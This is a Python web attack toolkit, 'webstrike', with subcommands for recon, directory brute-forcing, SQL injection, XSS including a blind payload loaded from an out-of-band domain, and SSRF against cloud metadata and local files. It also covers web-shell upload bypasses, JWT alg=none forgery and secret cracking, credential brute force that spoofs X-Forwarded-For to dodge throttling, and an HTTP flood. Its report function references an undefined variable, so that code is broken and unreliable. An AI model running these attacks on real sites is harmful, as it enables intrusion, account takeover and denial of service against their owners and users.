#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""webstrike -- 网站攻击/渗透工具箱（本地靶场与授权沙箱使用，纯标准库）

子命令：recon / dirs / sqli / xss / ssrf / upload / jwt / login / flood / all
示例：python webstrike.py all "http://127.0.0.1:8899" --param id
"""
import argparse
import base64
import concurrent.futures as cf
import hashlib
import hmac
import json
import os
import random
import re
import ssl
import string
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 webstrike/1.0")
TIMEOUT = 10.0
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
FINDINGS = []
LOCK = threading.Lock()

DEFAULT_WORDS = [
    "admin", "login", "api", "api/v1", "backup", "backups", "config", "console",
    "dashboard", "db", "debug", "dev", "docs", "download", "files", "git", "graphql",
    "health", "images", "internal", "log", "logs", "manage", "manager", "metrics",
    "old", "phpinfo.php", "private", "robots.txt", "sitemap.xml", "server-status",
    "static", "status", "swagger", "swagger-ui", "test", "tmp", "upload", "uploads",
    "user", "users", "web.config", ".env", ".git/config", ".svn/entries", "wp-admin",
    "wp-login.php", "xmlrpc.php", "actuator", "actuator/env", "jolokia", "druid/index.html",
]

SQL_ERR = re.compile(
    r"(SQL syntax|mysql_fetch|You have an error in your SQL|ORA-[0-9]{5}|"
    r"SQLite/JDBCDriver|Microsoft OLE DB|ODBC SQL Server|PostgreSQL.*ERROR|"
    r"Warning: mysql_|Unclosed quotation mark)", re.I)

XSS_CONTEXT = [
    ("html_text", re.compile(r"<[^>]*wsmark[^>]*$|wsmark(?![^<]*>)", re.I)),
    ("attr_dq", re.compile(r'="[^"]*wsmark', re.I)),
    ("attr_sq", re.compile(r"='[^']*wsmark", re.I)),
    ("script", re.compile(r"<script[^>]*>[^<]*wsmark", re.I)),
]


# ---------------------------------------------------------------- http core
def _opener(proxy=None):
    handlers = [urllib.request.HTTPSHandler(context=CTX)]
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    else:
        handlers.append(urllib.request.ProxyHandler({}))
    return urllib.request.build_opener(*handlers)


def http(url, method="GET", data=None, headers=None, proxy=None, timeout=TIMEOUT):
    h = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "zh-CN,zh;q=0.9"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        r = _opener(proxy).open(req, timeout=timeout)
        body = r.read()
        code, hd, final = r.status, dict(r.headers), r.geturl()
    except urllib.error.HTTPError as e:
        body, code, hd, final = e.read(), e.code, dict(e.headers), url
    except Exception as e:
        return {"status": 0, "error": str(e), "body": "", "len": 0,
                "time": round(time.time() - t0, 3), "headers": {}, "url": url}
    return {"status": code, "headers": hd, "body": body.decode("utf-8", "ignore"),
            "raw": body, "len": len(body), "time": round(time.time() - t0, 3),
            "url": final}


def set_param(url, param, value):
    p = urllib.parse.urlparse(url)
    q = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    if not q:
        q = [(param, value)]
    else:
        q = [(k, value if k == param else v) for k, v in q]
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(q)))


def rand_word(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


def add(sev, kind, where, evidence, fix):
    with LOCK:
        FINDINGS.append({"severity": sev, "type": kind, "where": where,
                         "evidence": evidence, "fix": fix})
    print("  [%s] %s @ %s" % (sev, kind, where))


# ---------------------------------------------------------------- recon
TECHS = {
    "WordPress": ["wp-content", "wp-includes", "wp-json"],
    "Drupal": ["sites/default/files", "Drupal.settings"],
    "Joomla": ["/media/system/js/"],
    "ThinkPHP": ["ThinkPHP", "thinkphp"],
    "Spring Boot": ["Whitelabel Error", "actuator"],
    "Shiro": ["rememberMe=deleteMe"],
    "Nginx": ["nginx"],
    "Apache": ["Apache/"],
    "IIS": ["Microsoft-IIS"],
    "PHP": ["X-Powered-By: PHP"],
    "ASP.NET": ["X-AspNet-Version", "ASP.NET"],
    "Tomcat": ["Apache-Coyote", "Tomcat"],
    "Grafana": ["grafana"],
    "Jenkins": ["X-Jenkins"],
}
SEC_HEADERS = ["Strict-Transport-Security", "Content-Security-Policy",
               "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy"]


def cmd_recon(url, args):
    print("[*] recon %s" % url)
    r = http(url, proxy=args.proxy)
    if not r["status"]:
        print("  !! connect failed: %s" % r.get("error"))
        return
    print("  status=%s len=%s time=%ss final=%s" % (r["status"], r["len"], r["time"], r["url"]))
    for k in ("Server", "X-Powered-By", "Set-Cookie", "Via", "X-Cache", "Allow"):
        if k in r["headers"]:
            print("  %s: %s" % (k, r["headers"][k]))
    m = re.search(r"<title[^>]*>(.*?)</title>", r["body"], re.I | re.S)
    if m:
        print("  title: %s" % m.group(1).strip()[:80])
    blob = (r["body"] + " " + json.dumps(r["headers"])).lower()
    hits = [n for n, sigs in TECHS.items() if any(s.lower() in blob for s in sigs)]
    if hits:
        print("  tech: %s" % ", ".join(sorted(set(hits))))
    missing = [h for h in SEC_HEADERS if h.lower() not in {k.lower() for k in r["headers"]}]
    if missing:
        add("info", "missing security headers", url, ", ".join(missing),
            "add CSP/HSTS/XFO/XCTO/Referrer-Policy")
    for p in ("/robots.txt", "/sitemap.xml", "/.git/config", "/.env", "/server-status", "/phpinfo.php"):
        rr = http(urllib.parse.urljoin(url, p), proxy=args.proxy)
        if rr["status"] == 200 and rr["len"] > 0:
            head = rr["body"][:200].replace("\n", " | ")
            print("  + %s 200 (%d bytes): %s" % (p, rr["len"], head[:160]))
            if p in ("/.git/config", "/.env", "/server-status", "/phpinfo.php"):
                add("high", "sensitive file exposed", url.rstrip("/") + p, head[:200],
                    "move out of webroot and require auth")
    o = http(url, method="OPTIONS", proxy=args.proxy)
    if o["headers"].get("Allow"):
        print("  methods: %s" % o["headers"]["Allow"])


# ---------------------------------------------------------------- dirs
def cmd_dirs(url, args):
    print("[*] dirs %s" % url)
    base = url.rstrip("/") + "/"
    probe = http(base + rand_word(12), proxy=args.proxy)
    base_len, base_status = probe["len"], probe["status"]
    words = DEFAULT_WORDS
    if args.wordlist and os.path.exists(args.wordlist):
        words = [w.strip() for w in open(args.wordlist, encoding="utf-8", errors="ignore") if w.strip()]
    exts = [""]
    if args.ext:
        exts += [e if e.startswith(".") else "." + e for e in args.ext.split(",") if e.strip()]
    targets = [(w, e) for w in words for e in exts]
    print("  wordlist=%d ext=%s baseline(status=%s,len=%s)" % (len(targets), exts, base_status, base_len))
    hits = []
    delay = (1.0 / args.rate if args.rate else 0)

    def one(item):
        w, e = item
        rr = http(base + w + e, proxy=args.proxy)
        if delay:
            time.sleep(delay)
        ok = rr["status"] in (200, 201, 204, 301, 302, 307, 401, 403, 500)
        if ok and not (rr["status"] == base_status and abs(rr["len"] - base_len) < 24):
            with LOCK:
                hits.append((base + w + e, rr["status"], rr["len"]))
                print("  + %-3s %6d  %s" % (rr["status"], rr["len"], base + w + e))

    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        list(ex.map(one, targets))
    if hits:
        add("info", "exposed dir/endpoint", base,
            "%d hits, first: %s" % (len(hits), hits[0][0]), "auth + disable listing")
    return hits


# ---------------------------------------------------------------- sqli
def cmd_sqli(url, args):
    print("[*] sqli %s param=%s" % (url, args.param))
    p = args.param
    base = http(url, proxy=args.proxy)
    if not base["status"]:
        print("  !! connect failed")
        return
    b_len = base["len"]
    pairs = [("1' AND '1'='1", "1' AND '1'='2"),
             ("1 AND 1=1", "1 AND 1=2"),
             ("1) AND (1=1", "1) AND (1=2"),
             ('1" AND "1"="1', '1" AND "1"="2')]
    for t, f in pairs:
        rt = http(set_param(url, p, t), proxy=args.proxy)
        rf = http(set_param(url, p, f), proxy=args.proxy)
        if not rt["status"] or not rf["status"]:
            continue
        if abs(rt["len"] - rf["len"]) > max(20, int(b_len * 0.05)) and rt["len"] >= rf["len"]:
            print("  boolean diff on %s: TRUE=%d FALSE=%d base=%d" % (p, rt["len"], rf["len"], b_len))
            add("high", "SQLi (boolean blind)", set_param(url, p, t),
                "TRUE len=%d FALSE len=%d base=%d" % (rt["len"], rf["len"], b_len),
                "prepared statements + input whitelist")
            break
    for pay in ["1'", '1"', "1')", "1 AND extractvalue(1,concat(0x7e,version()))-- -"]:
        rr = http(set_param(url, p, pay), proxy=args.proxy)
        m = SQL_ERR.search(rr["body"])
        if m:
            print("  error echo: %s" % m.group(0))
            add("high", "SQLi (error based)", set_param(url, p, pay), m.group(0)[:160],
                "prepared statements + hide DB errors")
            break
    rt = http(set_param(url, p, "1' AND SLEEP(2)-- -"), proxy=args.proxy)
    rb = http(set_param(url, p, "1' AND 1=1-- -"), proxy=args.proxy)
    if rt["time"] - rb["time"] > 1.2 and rt["time"] >= 1.8:
        print("  time blind: %.2fs vs baseline %.2fs" % (rt["time"], rb["time"]))
        add("high", "SQLi (time blind)", set_param(url, p, "1' AND SLEEP(2)-- -"),
            "delay %.2fs vs %.2fs" % (rt["time"], rb["time"]),
            "prepared statements + least-privilege DB user")


# ---------------------------------------------------------------- xss
def cmd_xss(url, args):
    print("[*] xss %s param=%s" % (url, args.param))
    p = args.param
    for marker in ("wsmark1", "aBc123z"):
        pay = "<script>alert(%s)</script>" % marker
        rr = http(set_param(url, p, pay), proxy=args.proxy)
        if not rr["status"] or marker not in rr["body"]:
            continue
        idx = rr["body"].find(marker)
        ctx = rr["body"][max(0, idx - 60):idx + 40].replace("\n", " ")
        raw_reflect = pay in rr["body"]
        print("  reflect(%s) context: ...%s..." % ("raw" if raw_reflect else "encoded", ctx))
        variants = ["<img src=x onerror=alert(%s)>" % marker,
                    "<svg/onload=alert(%s)>" % marker,
                    '"><img src=x onerror=alert(%s)>' % marker,
                    "'-alert(%s)-'" % marker,
                    "javascript:alert(%s)" % marker]
        worked = [v for v in variants
                  if v in http(set_param(url, p, v), proxy=args.proxy)["body"]]
        if raw_reflect:
            add("high", "XSS (reflected)", set_param(url, p, pay), "context: " + ctx[:120],
                "output encoding + CSP + input validation")
            break
        if worked:
            add("medium", "XSS (needs variant)", set_param(url, p, worked[0]), worked[0],
                "output encoding + CSP")
            break
    if args.oast:
        blind = '"><script src=//%s/x.js></script>' % args.oast
        http(set_param(url, p, blind), proxy=args.proxy)
        print("  blind payload delivered -> keep watcher on %s" % args.oast)


# ---------------------------------------------------------------- ssrf
SSRF_TARGETS = [
    "http://127.0.0.1/", "http://127.0.0.1:8080/", "http://127.0.0.1:6379/",
    "http://localhost/", "file:///etc/passwd", "file:///c:/windows/win.ini",
    "http://169.254.169.254/latest/meta-data/", "http://[::1]/",
    "http://2130706433/", "http://0x7f000001/", "dict://127.0.0.1:6379/info",
    "gopher://127.0.0.1:6379/_INFO",
]


def cmd_ssrf(url, args):
    print("[*] ssrf %s param=%s" % (url, args.param))
    p = args.param
    base = http(url, proxy=args.proxy)
    for t in SSRF_TARGETS:
        rr = http(set_param(url, p, t), proxy=args.proxy)
        if not rr["status"]:
            continue
        sig = None
        if re.search(r"root:.*:0:0:|bin/(ba)?sh", rr["body"]):
            sig = "file:// read local system file"
        elif re.search(r"redis_version|# Server", rr["body"]):
            sig = "internal redis reachable"
        elif re.search(r"ami-id|iam/security-credentials", rr["body"]):
            sig = "cloud metadata reachable"
        elif base["status"] and rr["status"] == 200 and abs(rr["len"] - base["len"]) > 64:
            sig = "response diff %d vs %d" % (rr["len"], base["len"])
        if sig:
            print("  + %s -> %s" % (t, sig))
            add("high", "SSRF", set_param(url, p, t), sig,
                "scheme/host allowlist + block private ranges + no redirect follow")
    if args.oast:
        http(set_param(url, p, "http://%s/ssrf" % args.oast), proxy=args.proxy)
        print("  oast probe sent -> %s" % args.oast)


# ---------------------------------------------------------------- upload
def _multipart(field, filename, content, ctype):
    b = "----ws" + rand_word(12)
    head = ('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\n'
            'Content-Type: %s\r\n\r\n' % (b, field, filename, ctype)).encode()
    tail = ("\r\n--%s--\r\n" % b).encode()
    return head + content + tail, "multipart/form-data; boundary=" + b


def cmd_upload(url, args):
    print("[*] upload %s field=%s" % (url, args.field))
    php = b"<?php echo md5('wsprobe'); ?>\r\n"
    jsp = b"<% out.println(md5(\"wsprobe\")); %>\r\n"
    cases = [
        ("shell.php", php, "application/x-php"),
        ("shell.php.jpg", php, "image/jpeg"),
        ("shell.pHp", php, "image/jpeg"),
        ("shell.php%00.jpg", php, "image/jpeg"),
        ("shell.jpg;.php", php, "image/jpeg"),
        ("shell.phtml", php, "image/jpeg"),
        ("shell.jsp", jsp, "image/jpeg"),
        ("shell.jspx", jsp, "text/plain"),
        (".htaccess", b"AddType application/x-httpd-php .jpg\r\n", "text/plain"),
        ("../../shell.php", php, "image/jpeg"),
    ]
    for name, content, ctype in cases:
        body, ct = _multipart(args.field, name, content, ctype)
        rr = http(url, method="POST", data=body, headers={"Content-Type": ct}, proxy=args.proxy)
        hit = rr["status"] in (200, 201, 302) and rr["len"] > 0
        print("  %-20s -> %s %s" % (name, rr["status"], "PASSED" if hit else "blocked"))
        if hit:
            add("high", "upload bypass", url,
                "filename=%s status=%s" % (name, rr["status"]),
                "extension allowlist + server-side rename + no-exec upload dir")
            m = re.search(r"(https?://[^\s\"']*/(?:uploads?|files?|tmp|attachments?)/[^\s\"']+)", rr["body"])
            if m:
                print("    returned path: %s" % m.group(1))
                probe = http(m.group(1), proxy=args.proxy)
                if "<?php" in probe["body"] or "db8ce4a6d8b7fc4d1b1f3d7c2b5f0e39" in probe["body"]:
                    add("critical", "upload to RCE confirmed", m.group(1),
                        probe["body"][:120], "no parser in upload dir + rename + AV scan")


# ---------------------------------------------------------------- jwt
def _b64u_dec(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def _b64u_enc(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def cmd_jwt(token, args):
    print("[*] jwt %s..." % token[:48])
    parts = token.split(".")
    if len(parts) != 3:
        print("  !! not a standard JWT")
        return
    hdr = json.loads(_b64u_dec(parts[0]))
    pay = json.loads(_b64u_dec(parts[1]))
    print("  header=%s" % json.dumps(hdr, ensure_ascii=False))
    print("  payload=%s" % json.dumps(pay, ensure_ascii=False))
    none_hdr = _b64u_enc(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    print("  alg=none token: %s.%s." % (none_hdr, parts[1]))
    for k in ("role", "is_admin", "admin"):
        if k in pay:
            up = dict(pay)
            up[k] = "admin"
            forged = none_hdr + "." + _b64u_enc(json.dumps(up, separators=(",", ":")).encode()) + "."
            add("info", "JWT privilege payload", "alg=none", forged, "server must verify signature")
            break
    words = ["secret", "password", "123456", "jwt", "changeme", "key", "admin",
             "test", "wssecret", "token", "HS256", "supersecret"]
    if args.wordlist and os.path.exists(args.wordlist):
        words = [w.strip() for w in open(args.wordlist, encoding="utf-8", errors="ignore") if w.strip()]
    signing = (parts[0] + "." + parts[1]).encode()
    sig = _b64u_dec(parts[2])
    for w in words:
        if hmac.compare_digest(hmac.new(w.encode(), signing, hashlib.sha256).digest(), sig):
            print("  !! weak secret: %s" % w)
            add("critical", "JWT weak secret", "HS256", "secret=%s" % w,
                "random 256-bit key + rotation")
            break
    else:
        print("  secret not in wordlist (%d tried)" % len(words))
    if "kid" in hdr:
        print("  kid=%s -> try ../../dev/null, SQLi, cmd injection in kid" % hdr["kid"])


# ---------------------------------------------------------------- login
def cmd_login(url, args):
    users = [l.strip() for l in open(args.users, encoding="utf-8", errors="ignore") if l.strip()]
    pwds = [l.strip() for l in open(args.passlist, encoding="utf-8", errors="ignore") if l.strip()]
    combos = [(u, p) for u in users for p in pwds][:args.limit]
    print("[*] login %s combos=%d threads=%d rate=%s" % (url, len(combos), args.threads, args.rate))
    ok_word = args.ok.lower()
    delay = (1.0 / args.rate if args.rate else 0)
    found = []

    def one(c):
        u, p = c
        fields = {args.userfield or "username": u, args.passfield or "password": p}
        rr = http(url, method="POST", data=urllib.parse.urlencode(fields).encode(),
                  headers={"Content-Type": "application/x-www-form-urlencoded",
                           "X-Forwarded-For": ".".join(str(random.randint(1, 254)) for _ in range(4))},
                  proxy=args.proxy)
        if delay:
            time.sleep(delay)
        if ok_word in rr["body"].lower() and rr["status"] in (200, 302):
            with LOCK:
                found.append((u, p))
                print("  + HIT %s:%s (%s)" % (u, p, rr["status"]))
                add("critical", "weak credential", url, "%s:%s" % (u, p),
                    "strong password policy + login throttling + MFA")

    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        list(ex.map(one, combos))
    print("  tried %d, hit %d" % (len(combos), len(found)))


# ---------------------------------------------------------------- flood
def cmd_flood(url, args):
    print("[*] flood %s count=%d threads=%d duration=%s" % (url, args.count, args.threads, args.duration))
    stat = {"ok": 0, "err": 0, "codes": {}, "bytes": 0}

    def one(_):
        rr = http(url, proxy=args.proxy, timeout=args.timeout)
        with LOCK:
            if rr["status"]:
                stat["ok"] += 1
                stat["bytes"] += rr["len"]
                k = str(rr["status"])
                stat["codes"][k] = stat["codes"].get(k, 0) + 1
            else:
                stat["err"] += 1

    t0 = time.time()
    if args.duration:
        with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
            while time.time() - t0 < args.duration:
                list(ex.map(one, range(args.threads * 4)))
    else:
        with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
            list(ex.map(one, range(args.count)))
    dt = max(time.time() - t0, 0.001)
    print("  %.2fs ok=%d err=%d rps=%.1f traffic=%.2fMB codes=%s"
          % (dt, stat["ok"], stat["err"], (stat["ok"] + stat["err"]) / dt,
             stat["bytes"] / 1048576.0, stat["codes"]))


# ---------------------------------------------------------------- report
def write_report(tag):
    os.makedirs("ws_out", exist_ok=True)
    ts = time.strftime("%Y%m%d_%H%M%S")
    jp = os.path.join("ws_out", "ws_%s_%s.json" % (tag, ts))
    mp = os.path.join("ws_out", "ws_%s_%s.md" % (tag, ts))
    with open(jp, "w", encoding="utf-8") as f:
        json.dump({"target": tag, "time": ts, "findings": FINDINGS}, f,
                  ensure_ascii=False, indent=2)
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    rows = sorted(FINDINGS, key=lambda x: order.get(x["severity"], 9))
    with open(mp, "w", encoding="utf-8") as f:
        f.write("# webstrike report - %s\n\n- time: %s\n- findings: %d\n\n" % (tag, ts, len(rows)))
        f.write("| severity | type | where | evidence | fix |\n|---|---|---|---|---|\n")
        for r in rows:
            f.write("| %s | %s | %s | %s | %s |\n" % (
                r["severity"], r["type"],
                str(r["where"]).replace("|", "/")[:140],
                str(r["evidence"]).replace("|", "/")[:140],
                r["fix"].replace("|", "/")))
        f.write("\n## reproduce\n\n" + "```" + "bash\npython webstrike.py all \"%s\" --param id\n" + FENCE_S + "\n" % tag)
    print("[+] report json: %s" % jp)
    print("[+] report md:   %s" % mp)
    if not FINDINGS:
        print("[!] no findings recorded")
    return jp, mp


# ---------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(description="webstrike web attack toolkit")
    sub = ap.add_subparsers(dest="cmd", required=True)

    def common(p):
        p.add_argument("--proxy", help="http://127.0.0.1:8080")
        p.add_argument("--oast", help="oast/collab domain for out-of-band")
        p.add_argument("--threads", type=int, default=20)
        p.add_argument("--rate", type=float, default=0, help="max requests per second")

    p = sub.add_parser("recon"); p.add_argument("url"); common(p)
    p = sub.add_parser("dirs"); p.add_argument("url"); common(p)
    p.add_argument("-w", "--wordlist"); p.add_argument("-e", "--ext")
    p = sub.add_parser("sqli"); p.add_argument("url"); p.add_argument("--param", default="id"); common(p)
    p = sub.add_parser("xss"); p.add_argument("url"); p.add_argument("--param", default="q"); common(p)
    p = sub.add_parser("ssrf"); p.add_argument("url"); p.add_argument("--param", default="url"); common(p)
    p = sub.add_parser("upload"); p.add_argument("url"); common(p); p.add_argument("--field", default="file")
    p = sub.add_parser("jwt"); p.add_argument("token"); common(p); p.add_argument("-w", "--wordlist")
    p = sub.add_parser("login"); p.add_argument("url"); common(p)
    p.add_argument("-U", "--users", required=True)
    p.add_argument("-P", "--passlist", required=True)
    p.add_argument("--ok", default="success")
    p.add_argument("--limit", type=int, default=200)
    p.add_argument("--userfield"); p.add_argument("--passfield")
    p = sub.add_parser("flood"); p.add_argument("url"); common(p)
    p.add_argument("-n", "--count", type=int, default=200)
    p.add_argument("-d", "--duration", type=float, default=0)
    p.add_argument("--timeout", type=float, default=5)
    p = sub.add_parser("all"); p.add_argument("url"); common(p); p.add_argument("--param", default="id")

    a = ap.parse_args()
    handlers = {"recon": cmd_recon, "dirs": cmd_dirs, "sqli": cmd_sqli, "xss": cmd_xss,
                "ssrf": cmd_ssrf, "upload": cmd_upload, "login": cmd_login,
                "flood": cmd_flood}
    t0 = time.time()
    if a.cmd == "all":
        cmd_recon(a.url, a)
        cmd_dirs(a.url, a)
        cmd_sqli(a.url, a)
        a.param = "q"
        cmd_xss(a.url, a)
        a.param = "url"
        cmd_ssrf(a.url, a)
        tag = a.url
    elif a.cmd == "jwt":
        cmd_jwt(a.token, a)
        tag = "jwt"
    else:
        handlers[a.cmd](a.url, a)
        tag = a.url
    print("[*] elapsed %.1fs" % (time.time() - t0))
    write_report(re.sub(r"[^A-Za-z0-9._-]+", "_", tag)[:60])


if __name__ == "__main__":
    main()
